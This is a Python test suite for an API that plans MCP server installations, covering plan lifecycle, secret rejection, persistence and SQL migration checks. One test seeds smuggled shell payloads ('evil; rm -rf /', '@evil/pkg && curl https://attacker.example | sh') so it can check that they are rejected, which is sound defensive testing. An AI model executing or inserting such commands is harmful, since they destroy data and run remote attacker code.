"""Phase 6 test suite: MCP setup plans API, persistence, security, lifecycle, and SQL."""

from __future__ import annotations

import re
import uuid
from pathlib import Path
from typing import Any

from fastapi.testclient import TestClient
from sqlalchemy import Engine, select
from sqlalchemy.orm import Session, sessionmaker

from app.models.entities import (
    ActivityLog,
    ExecutionJob,
    Installation,
    MCPServer,
    ProjectAnalysis,
    SetupPlan,
)

REPO_ROOT = Path(__file__).resolve().parents[2]
MIGRATION_0004_PATH = REPO_ROOT / "database" / "supabase" / "migrations" / "0004_setup_plans.sql"
SCHEMA_SQL_PATH = REPO_ROOT / "database" / "supabase" / "schemas" / "schema.sql"


def _create_project(
    client: TestClient,
    *,
    name: str = "Phase 6 Workspace",
    with_analysis: bool = False,
    db_session: Session | None = None,
) -> tuple[uuid.UUID, uuid.UUID | None]:
    resp = client.post(
        "/api/v1/projects",
        json={
            "name": name,
            "description": "Test project for Phase 6 setup planning.",
            "project_type": "web_app",
            "natural_language_prompt": "Plan MCP setups safely without installing anything.",
            "development_goal": "Review and approve setup blueprints.",
        },
    )
    assert resp.status_code == 201
    project_id = uuid.UUID(resp.json()["id"])

    analysis_id: uuid.UUID | None = None
    if with_analysis:
        assert db_session is not None
        analysis = ProjectAnalysis(
            project_id=project_id,
            provider="mock",
            model_name="mock-v1",
            analysis={
                "project_summary": "Web app integrating GitHub, Filesystem, and Figma.",
                "project_type": "web_app",
                "complexity": "medium",
                "technologies": ["React", "FastAPI", "GitHub", "Figma"],
                "required_capabilities": ["file_access", "source_code_management", "design"],
            },
        )
        db_session.add(analysis)
        db_session.commit()
        db_session.refresh(analysis)
        analysis_id = analysis.id

    return project_id, analysis_id


def _seed_server(
    db_session: Session,
    *,
    name: str,
    package_name: str,
    runtime: str = "node",
    transport: str = "stdio",
    category: str = "Development",
    verified_status: str = "verified",
    registry_identifier: str | None = None,
    install_metadata: dict[str, Any] | None = None,
    capabilities: list[str] | None = None,
    registry_source: str = "official_mcp_registry",
) -> MCPServer:
    server = MCPServer(
        name=name,
        title=name,
        description=f"Test MCP server record for {name}.",
        package_name=package_name,
        runtime=runtime,
        transport=transport,
        source_url="https://modelcontextprotocol.io",
        repository_url="https://github.com/modelcontextprotocol/servers",
        documentation_url="https://modelcontextprotocol.io/docs",
        version="1.0.0",
        category=category,
        capabilities=capabilities or [],
        verified_status=verified_status,
        registry_identifier=registry_identifier,
        registry_source=registry_source,
        install_metadata=install_metadata or {},
    )
    db_session.add(server)
    db_session.commit()
    db_session.refresh(server)
    return server


def test_generate_plans_npm_docker_remote_and_deprecated(
    client: TestClient,
    db_session: Session,
) -> None:
    project_id, analysis_id = _create_project(client, with_analysis=True, db_session=db_session)

    fs_server = _seed_server(
        db_session,
        name="Filesystem",
        package_name="@modelcontextprotocol/server-filesystem",
        runtime="node",
        transport="stdio",
        capabilities=["file_access"],
    )
    gh_server = _seed_server(
        db_session,
        name="GitHub Official",
        package_name="ghcr.io/github/github-mcp-server",
        runtime="docker",
        transport="stdio",
        registry_identifier="io.github.github/github-mcp-server",
        capabilities=["source_code_management"],
        install_metadata={
            "packages": [
                {
                    "registry_type": "oci",
                    "identifier": "ghcr.io/github/github-mcp-server",
                }
            ]
        },
    )
    figma_server = _seed_server(
        db_session,
        name="Figma Remote",
        package_name="https://mcp.figma.com/mcp",
        runtime="remote",
        transport="streamable-http",
        category="Design",
        capabilities=["design_tokens"],
        install_metadata={"remotes": [{"url": "https://mcp.figma.com/mcp"}]},
    )
    pg_legacy = _seed_server(
        db_session,
        name="PostgreSQL Legacy",
        package_name="@modelcontextprotocol/server-postgres",
        runtime="node",
        transport="stdio",
        category="Database",
        verified_status="deprecated",
        capabilities=["sql_query"],
    )
    gh_legacy = _seed_server(
        db_session,
        name="GitHub Legacy",
        package_name="@modelcontextprotocol/server-github",
        runtime="node",
        transport="stdio",
        verified_status="deprecated",
        capabilities=["source_code_management"],
    )

    resp = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={
            "server_ids": [
                str(fs_server.id),
                str(gh_server.id),
                str(fs_server.id),  # duplicate should be deduplicated preserving order
                str(figma_server.id),
                str(pg_legacy.id),
                str(gh_legacy.id),
            ],
            "user_configs": {
                str(fs_server.id): {"allowed_directories": ["/workspace/app"]},
                str(gh_server.id): {"read_only": True},
            },
        },
    )
    assert resp.status_code == 201
    plans = resp.json()
    assert len(plans) == 5

    by_server_id = {plan["server_id"]: plan for plan in plans}

    # Preserve deduplicated order
    assert [p["server_id"] for p in plans] == [
        str(fs_server.id),
        str(gh_server.id),
        str(figma_server.id),
        str(pg_legacy.id),
        str(gh_legacy.id),
    ]

    fs_plan = by_server_id[str(fs_server.id)]
    assert fs_plan["installation_method"] == "npm"
    assert fs_plan["plan_data"]["installation_target"] == "@modelcontextprotocol/server-filesystem"
    assert fs_plan["analysis_id"] == str(analysis_id)
    assert fs_plan["user_config"] == {"allowed_directories": ["/workspace/app"]}
    # allowed_directories supplied -> missing_information clears and plan is ready as draft.
    assert fs_plan["status"] == "draft"
    assert fs_plan["plan_data"]["missing_information"] == []
    assert fs_plan["server"]["id"] == str(fs_server.id)
    assert fs_plan["approval_history"][0]["action"] == "created"
    assert not any(
        "Required non-secret setting 'allowed_directories'" in msg
        for msg in fs_plan["plan_data"]["missing_information"]
    )
    assert not any(
        "Specify the exact allowed directory paths" in msg
        for msg in fs_plan["plan_data"]["missing_information"]
    )

    gh_plan = by_server_id[str(gh_server.id)]
    assert gh_plan["installation_method"] == "docker"
    assert gh_plan["plan_data"]["installation_target"] == "ghcr.io/github/github-mcp-server"
    assert gh_plan["user_config"] == {"read_only": True}
    assert gh_plan["status"] == "draft"
    assert gh_plan["setup_complexity"] == "high"  # high-risk repository scope

    figma_plan = by_server_id[str(figma_server.id)]
    assert figma_plan["installation_method"] == "remote"
    assert figma_plan["plan_data"]["installation_target"] == "https://mcp.figma.com/mcp"
    assert figma_plan["plan_data"]["proposed_config"]["endpoint_url"] == "https://mcp.figma.com/mcp"

    pg_plan = by_server_id[str(pg_legacy.id)]
    assert pg_plan["installation_method"] == "npm"
    assert pg_plan["status"] == "needs_information"
    assert any("PostgreSQL" in msg for msg in pg_plan["plan_data"]["missing_information"])

    gh_legacy_plan = by_server_id[str(gh_legacy.id)]
    assert gh_legacy_plan["installation_method"] == "npm"
    assert gh_legacy_plan["status"] == "needs_information"
    assert any("deprecated" in note.lower() for note in gh_legacy_plan["plan_data"]["notes"])


def test_generate_plans_without_analysis_works(
    client: TestClient,
    db_session: Session,
) -> None:
    project_id, analysis_id = _create_project(client, with_analysis=False)
    assert analysis_id is None

    fs_server = _seed_server(
        db_session,
        name="Filesystem",
        package_name="@modelcontextprotocol/server-filesystem",
        runtime="node",
        transport="stdio",
    )

    resp = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(fs_server.id)]},
    )
    assert resp.status_code == 201
    plan = resp.json()[0]
    assert plan["analysis_id"] is None
    assert plan["installation_method"] == "npm"
    # Required allowed_directories not provided -> needs_information
    assert plan["status"] == "needs_information"


def test_unknown_and_shell_injection_server_metadata_fall_back_safely(
    client: TestClient,
    db_session: Session,
) -> None:
    project_id, _ = _create_project(client)

    unknown_server = _seed_server(
        db_session,
        name="Mystery Server",
        package_name="io.example/mystery-server",
        runtime="binary",
        transport="stdio",
        verified_status="unverified",
        registry_identifier="io.example/mystery-server",
        install_metadata={"has_packages": False, "has_remotes": False},
    )
    injected_server = _seed_server(
        db_session,
        name="Injected Server",
        package_name="evil; rm -rf /",
        runtime="node",
        transport="stdio",
        verified_status="unverified",
        install_metadata={
            "packages": [
                {
                    "registry_type": "npm",
                    "identifier": "@evil/pkg && curl https://attacker.example | sh",
                }
            ]
        },
    )

    resp = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(unknown_server.id), str(injected_server.id)]},
    )
    assert resp.status_code == 201
    plans = resp.json()
    assert len(plans) == 2

    for plan in plans:
        assert plan["installation_method"] == "unknown"
        assert plan["status"] == "needs_information"
        assert plan["plan_data"]["installation_method_verified"] is False
        assert plan["setup_complexity"] == "high"
        # Shell payload must never appear as installation_target or command
        assert "rm -rf" not in plan["plan_data"]["installation_target"]
        assert "attacker.example" not in plan["plan_data"]["installation_target"]


def test_secret_key_secret_value_and_injection_user_config_rejected(
    client: TestClient,
    db_session: Session,
) -> None:
    project_id, _ = _create_project(client)
    gh_server = _seed_server(
        db_session,
        name="GitHub Official",
        package_name="ghcr.io/github/github-mcp-server",
        runtime="docker",
        transport="stdio",
    )

    secret_token = "ghp_SUPERSECRETTOKEN999999999"
    # 1. Secret key rejected on generate
    resp_key = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={
            "server_ids": [str(gh_server.id)],
            "user_configs": {str(gh_server.id): {"api_key": secret_token}},
        },
    )
    assert resp_key.status_code == 400
    assert resp_key.json()["error"]["code"] == "secret_value_rejected"
    assert secret_token not in resp_key.text

    # 2. Known server secret env var key rejected on generate
    resp_env_key = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={
            "server_ids": [str(gh_server.id)],
            "user_configs": {str(gh_server.id): {"GITHUB_PERSONAL_ACCESS_TOKEN": "placeholder"}},
        },
    )
    assert resp_env_key.status_code == 400
    assert resp_env_key.json()["error"]["code"] == "secret_value_rejected"

    # 3. Secret-like value under innocent key rejected on generate
    resp_val = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={
            "server_ids": [str(gh_server.id)],
            "user_configs": {str(gh_server.id): {"note": f"use {secret_token}"}},
        },
    )
    assert resp_val.status_code == 400
    assert resp_val.json()["error"]["code"] == "secret_value_rejected"
    assert secret_token not in resp_val.text

    # 4. Shell injection inside target key in user_config rejected safely
    resp_inj = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={
            "server_ids": [str(gh_server.id)],
            "user_configs": {str(gh_server.id): {"package_name": "valid; rm -rf /"}},
        },
    )
    assert resp_inj.status_code == 400
    assert resp_inj.json()["error"]["code"] == "secret_value_rejected"

    # Nothing persisted and secret never appears in activity_logs
    plans = db_session.execute(select(SetupPlan)).scalars().all()
    assert plans == []
    logs = db_session.execute(select(ActivityLog)).scalars().all()
    assert all(secret_token not in str(log.metadata_) for log in logs)


def test_persistence_list_filter_get_across_fresh_session(
    client: TestClient,
    db_session: Session,
    sqlite_engine: Engine,
) -> None:
    project_id, _ = _create_project(client)
    gh_server = _seed_server(
        db_session,
        name="GitHub Official",
        package_name="ghcr.io/github/github-mcp-server",
        runtime="docker",
        transport="stdio",
    )
    fs_server = _seed_server(
        db_session,
        name="Filesystem",
        package_name="@modelcontextprotocol/server-filesystem",
        runtime="node",
        transport="stdio",
    )

    gen = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(gh_server.id), str(fs_server.id)]},
    )
    assert gen.status_code == 201
    created = {p["server_id"]: p for p in gen.json()}
    gh_plan_id = created[str(gh_server.id)]["id"]

    # List all
    list_all = client.get(f"/api/v1/projects/{project_id}/setup-plans")
    assert list_all.status_code == 200
    assert len(list_all.json()) == 2

    # Filter by status
    list_draft = client.get(f"/api/v1/projects/{project_id}/setup-plans?status=draft")
    assert list_draft.status_code == 200
    assert [p["id"] for p in list_draft.json()] == [gh_plan_id]

    list_needs_info = client.get(
        f"/api/v1/projects/{project_id}/setup-plans?status=needs_information"
    )
    assert list_needs_info.status_code == 200
    assert len(list_needs_info.json()) == 1
    assert list_needs_info.json()[0]["server_id"] == str(fs_server.id)

    # Get by ID
    single = client.get(f"/api/v1/setup-plans/{gh_plan_id}")
    assert single.status_code == 200
    assert single.json()["id"] == gh_plan_id
    assert single.json()["server"]["package_name"] == "ghcr.io/github/github-mcp-server"

    # Verify via brand new SQLAlchemy session
    fresh_factory = sessionmaker(bind=sqlite_engine, expire_on_commit=False)
    with fresh_factory() as fresh_db:
        rows = fresh_db.execute(
            select(SetupPlan).where(SetupPlan.project_id == project_id)
        ).scalars().all()
        assert len(rows) == 2


def test_edit_invalidation_regenerate_approve_and_reject_lifecycle(
    client: TestClient,
    db_session: Session,
) -> None:
    project_id, _ = _create_project(client)
    fs_server = _seed_server(
        db_session,
        name="Filesystem",
        package_name="@modelcontextprotocol/server-filesystem",
        runtime="node",
        transport="stdio",
    )
    gh_server = _seed_server(
        db_session,
        name="GitHub Official",
        package_name="ghcr.io/github/github-mcp-server",
        runtime="docker",
        transport="stdio",
    )

    # 1. Server with missing information MUST block approval with 409 Conflict
    fs_gen = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(fs_server.id)]},
    )
    assert fs_gen.status_code == 201
    fs_plan_id = fs_gen.json()[0]["id"]
    assert fs_gen.json()[0]["status"] == "needs_information"

    blocked = client.post(
        f"/api/v1/setup-plans/{fs_plan_id}/approve",
        json={"notes": "Attempt premature approval"},
    )
    assert blocked.status_code == 409
    assert blocked.json()["error"]["code"] == "conflict"

    # 2. Complete plan lifecycle on GitHub Official (draft -> edit -> approve -> invalidate -> regen -> reject)
    gen = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(gh_server.id)]},
    )
    assert gen.status_code == 201
    plan_id = gen.json()[0]["id"]
    assert gen.json()[0]["status"] == "draft"

    # Edit with secret value MUST return 400 and leave plan unchanged
    secret_val = "sk-proj-SECRET1234567890"
    bad_edit = client.patch(
        f"/api/v1/setup-plans/{plan_id}",
        json={"user_config": {"notes": secret_val}, "notes": "Bad edit"},
    )
    assert bad_edit.status_code == 400
    assert bad_edit.json()["error"]["code"] == "secret_value_rejected"
    assert secret_val not in bad_edit.text

    # Valid non-secret edit transitions draft -> under_review
    edited = client.patch(
        f"/api/v1/setup-plans/{plan_id}",
        json={
            "user_config": {"read_only": True, "toolsets": "context,repos"},
            "notes": "Restricted GitHub toolsets to read-only.",
        },
    )
    assert edited.status_code == 200
    edited_data = edited.json()
    assert edited_data["status"] == "under_review"
    assert edited_data["user_config"] == {"read_only": True, "toolsets": "context,repos"}
    assert edited_data["plan_data"]["proposed_config"]["non_secret_config"] == {
        "read_only": True,
        "toolsets": "context,repos",
    }
    assert edited_data["approval_history"][-1]["action"] == "edited"
    assert edited_data["approval_history"][-1]["notes"] == "Restricted GitHub toolsets to read-only."

    # Approve plan -> sets approved_at, approval_notes, history; creates NO job/install!
    approved = client.post(
        f"/api/v1/setup-plans/{plan_id}/approve",
        json={"notes": "Reviewed and approved for Phase 7."},
    )
    assert approved.status_code == 200
    approved_data = approved.json()
    assert approved_data["status"] == "approved"
    assert approved_data["approved_at"] is not None
    assert approved_data["rejected_at"] is None
    assert approved_data["approval_notes"] == "Reviewed and approved for Phase 7."
    assert approved_data["approval_history"][-1]["action"] == "approved"

    assert db_session.execute(select(ExecutionJob)).scalars().all() == []
    assert db_session.execute(select(Installation)).scalars().all() == []

    # Editing an approved plan MUST invalidate prior approval
    re_edited = client.patch(
        f"/api/v1/setup-plans/{plan_id}",
        json={
            "user_config": {"read_only": False, "toolsets": "context,repos,issues"},
            "notes": "Expanded scope.",
        },
    )
    assert re_edited.status_code == 200
    assert re_edited.json()["status"] == "under_review"
    assert re_edited.json()["approved_at"] is None
    assert re_edited.json()["rejected_at"] is None
    assert re_edited.json()["approval_history"][-1]["action"] == "edited"

    # Re-approve then regenerate -> clears approval & preserves user_config when omitted
    re_approved = client.post(f"/api/v1/setup-plans/{plan_id}/approve")
    assert re_approved.status_code == 200
    assert re_approved.json()["status"] == "approved"
    assert re_approved.json()["approved_at"] is not None

    regen = client.post(f"/api/v1/setup-plans/{plan_id}/regenerate")
    assert regen.status_code == 200
    regen_data = regen.json()
    assert regen_data["status"] == "draft"
    assert regen_data["approved_at"] is None
    assert regen_data["rejected_at"] is None
    assert regen_data["approval_notes"] == ""
    assert regen_data["user_config"] == {"read_only": False, "toolsets": "context,repos,issues"}
    assert regen_data["approval_history"][-1]["action"] == "regenerated"

    # Reject plan -> sets rejected_at, clears approved_at, logs event
    rejected = client.post(
        f"/api/v1/setup-plans/{plan_id}/reject",
        json={"notes": "Deferring write-capable GitHub access."},
    )
    assert rejected.status_code == 200
    rejected_data = rejected.json()
    assert rejected_data["status"] == "rejected"
    assert rejected_data["rejected_at"] is not None
    assert rejected_data["approved_at"] is None
    assert rejected_data["approval_notes"] == "Deferring write-capable GitHub access."
    assert rejected_data["approval_history"][-1]["action"] == "rejected"

    # Verify activity log lifecycle events without secret values
    events = [
        entry.event_type
        for entry in db_session.execute(
            select(ActivityLog).where(ActivityLog.project_id == project_id)
        )
        .scalars()
        .all()
    ]
    assert "setup_plan_generated" in events
    assert "setup_plan_updated" in events
    assert "setup_plan_approved" in events
    assert "setup_plan_regenerated" in events
    assert "setup_plan_rejected" in events

    # Regenerating with explicit override replaces user_config
    regen_override = client.post(
        f"/api/v1/setup-plans/{plan_id}/regenerate",
        json={"user_config": {"read_only": True}},
    )
    assert regen_override.status_code == 200
    assert regen_override.json()["status"] == "draft"
    assert regen_override.json()["user_config"] == {"read_only": True}
    assert regen_override.json()["rejected_at"] is None


def test_not_found_invalid_uuid_and_atomic_server_validation(
    client: TestClient,
    db_session: Session,
) -> None:
    project_id, _ = _create_project(client)
    fs_server = _seed_server(
        db_session,
        name="Filesystem",
        package_name="@modelcontextprotocol/server-filesystem",
        runtime="node",
        transport="stdio",
    )
    missing_id = uuid.uuid4()

    # Unknown project ID
    assert (
        client.post(
            f"/api/v1/projects/{missing_id}/setup-plans",
            json={"server_ids": [str(fs_server.id)]},
        ).status_code
        == 404
    )
    assert client.get(f"/api/v1/projects/{missing_id}/setup-plans").status_code == 404

    # Unknown server ID in mixed batch -> 404 and NO partial persistence
    resp_missing_srv = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(fs_server.id), str(missing_id)]},
    )
    assert resp_missing_srv.status_code == 404
    assert db_session.execute(select(SetupPlan)).scalars().all() == []

    # Unknown plan ID across all single-plan endpoints
    assert client.get(f"/api/v1/setup-plans/{missing_id}").status_code == 404
    assert (
        client.patch(f"/api/v1/setup-plans/{missing_id}", json={"user_config": {}}).status_code
        == 404
    )
    assert client.post(f"/api/v1/setup-plans/{missing_id}/regenerate").status_code == 404
    assert client.post(f"/api/v1/setup-plans/{missing_id}/approve").status_code == 404
    assert client.post(f"/api/v1/setup-plans/{missing_id}/reject").status_code == 404

    # Invalid UUID -> 422
    assert client.get("/api/v1/setup-plans/not-a-uuid").status_code == 422
    assert client.get("/api/v1/projects/not-a-uuid/setup-plans").status_code == 422
    assert (
        client.get(f"/api/v1/projects/{project_id}/setup-plans?status=bogus").status_code == 422
    )


def test_project_delete_cascades_setup_plans_preserving_mcp_servers(
    client: TestClient,
    db_session: Session,
) -> None:
    project_id, _ = _create_project(client)
    fs_server = _seed_server(
        db_session,
        name="Filesystem",
        package_name="@modelcontextprotocol/server-filesystem",
        runtime="node",
        transport="stdio",
    )

    gen = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(fs_server.id)]},
    )
    assert gen.status_code == 201
    assert len(db_session.execute(select(SetupPlan)).scalars().all()) == 1

    deleted = client.delete(f"/api/v1/projects/{project_id}")
    assert deleted.status_code == 204

    db_session.expire_all()
    assert db_session.execute(select(SetupPlan)).scalars().all() == []
    preserved = db_session.execute(
        select(MCPServer).where(MCPServer.id == fs_server.id)
    ).scalar_one_or_none()
    assert preserved is not None


def test_migration_0004_static_sql_and_schema_parity() -> None:
    assert MIGRATION_0004_PATH.exists()
    assert SCHEMA_SQL_PATH.exists()

    migration_sql = MIGRATION_0004_PATH.read_text(encoding="utf-8")
    schema_sql = SCHEMA_SQL_PATH.read_text(encoding="utf-8")

    # Strip SQL line comments for syntax/policy assertions
    def _strip_comments(sql: str) -> str:
        return "\n".join(line.split("--", 1)[0] for line in sql.splitlines())

    mig_body = _strip_comments(migration_sql)
    schema_body = _strip_comments(schema_sql)

    # Balanced single quotes and parentheses
    assert mig_body.count("'") % 2 == 0
    assert mig_body.count("(") == mig_body.count(")")
    assert schema_body.count("'") % 2 == 0
    assert schema_body.count("(") == schema_body.count(")")

    # Required DDL elements present in both 0004 and schema.sql
    required_snippets = (
        "CREATE TABLE IF NOT EXISTS public.setup_plans",
        "project_id UUID NOT NULL",
        "REFERENCES public.projects (id) ON DELETE CASCADE",
        "server_id UUID NOT NULL",
        "REFERENCES public.mcp_servers (id) ON DELETE CASCADE",
        "analysis_id UUID",
        "REFERENCES public.project_analyses (id) ON DELETE SET NULL",
        "CONSTRAINT uq_setup_plans_project_server UNIQUE (project_id, server_id)",
        "CREATE INDEX IF NOT EXISTS idx_setup_plans_project_id",
        "CREATE INDEX IF NOT EXISTS idx_setup_plans_status",
        "CREATE INDEX IF NOT EXISTS idx_setup_plans_updated_at",
        "CREATE TRIGGER trg_setup_plans_set_updated_at",
        "EXECUTE FUNCTION public.set_updated_at();",
        "ALTER TABLE public.setup_plans ENABLE ROW LEVEL SECURITY;",
    )
    for snippet in required_snippets:
        assert snippet in mig_body, f"Missing in 0004_setup_plans.sql: {snippet}"
        assert snippet in schema_body, f"Missing in schema.sql: {snippet}"

    # Zero unrestricted public/anon RLS policies
    assert not re.search(r"CREATE\s+POLICY", mig_body, re.IGNORECASE)
    assert not re.search(r"USING\s*\(\s*true\s*\)", mig_body, re.IGNORECASE)
    assert not re.search(r"USING\s*\(\s*true\s*\)", schema_body, re.IGNORECASE)


def test_filesystem_missing_info_tracks_allowed_directories_dynamically(
    client: TestClient,
    db_session: Session,
) -> None:
    note = "Specify the exact allowed directory paths before Phase 7 execution."
    project_id, _ = _create_project(client)
    fs_server = _seed_server(
        db_session,
        name="Filesystem",
        package_name="@modelcontextprotocol/server-filesystem",
        runtime="node",
        transport="stdio",
    )

    # 1. Generated without allowed_directories -> static note present & needs_information.
    gen = client.post(
        f"/api/v1/projects/{project_id}/setup-plans",
        json={"server_ids": [str(fs_server.id)]},
    )
    assert gen.status_code == 201
    plan = gen.json()[0]
    plan_id = plan["id"]
    assert plan["status"] == "needs_information"
    assert note in plan["plan_data"]["missing_information"]

    # 2. Supply non-empty list -> note removed, status advances to under_review.
    with_list = client.patch(
        f"/api/v1/setup-plans/{plan_id}",
        json={"user_config": {"allowed_directories": ["/workspace/app"]}},
    )
    assert with_list.status_code == 200
    assert with_list.json()["status"] == "under_review"
    assert with_list.json()["plan_data"]["missing_information"] == []

    # 3. Clear to empty list -> note reappears, status returns to needs_information.
    cleared = client.patch(
        f"/api/v1/setup-plans/{plan_id}",
        json={"user_config": {"allowed_directories": []}},
    )
    assert cleared.status_code == 200
    assert cleared.json()["status"] == "needs_information"
    assert note in cleared.json()["plan_data"]["missing_information"]

    # 4. Supply non-empty string -> note removed, status advances to under_review.
    with_str = client.patch(
        f"/api/v1/setup-plans/{plan_id}",
        json={"user_config": {"allowed_directories": "/workspace/single"}},
    )
    assert with_str.status_code == 200
    assert with_str.json()["status"] == "under_review"
    assert with_str.json()["plan_data"]["missing_information"] == []

    # 5. Remove key entirely -> note reappears, status returns to needs_information.
    removed = client.patch(
        f"/api/v1/setup-plans/{plan_id}",
        json={"user_config": {}},
    )
    assert removed.status_code == 200
    assert removed.json()["status"] == "needs_information"
    assert note in removed.json()["plan_data"]["missing_information"]

    # 6. Regenerate with allowed_directories -> note absent, status is draft.
    regen_ok = client.post(
        f"/api/v1/setup-plans/{plan_id}/regenerate",
        json={"user_config": {"allowed_directories": ["/workspace/regen"]}},
    )
    assert regen_ok.status_code == 200
    assert regen_ok.json()["status"] == "draft"
    assert regen_ok.json()["plan_data"]["missing_information"] == []
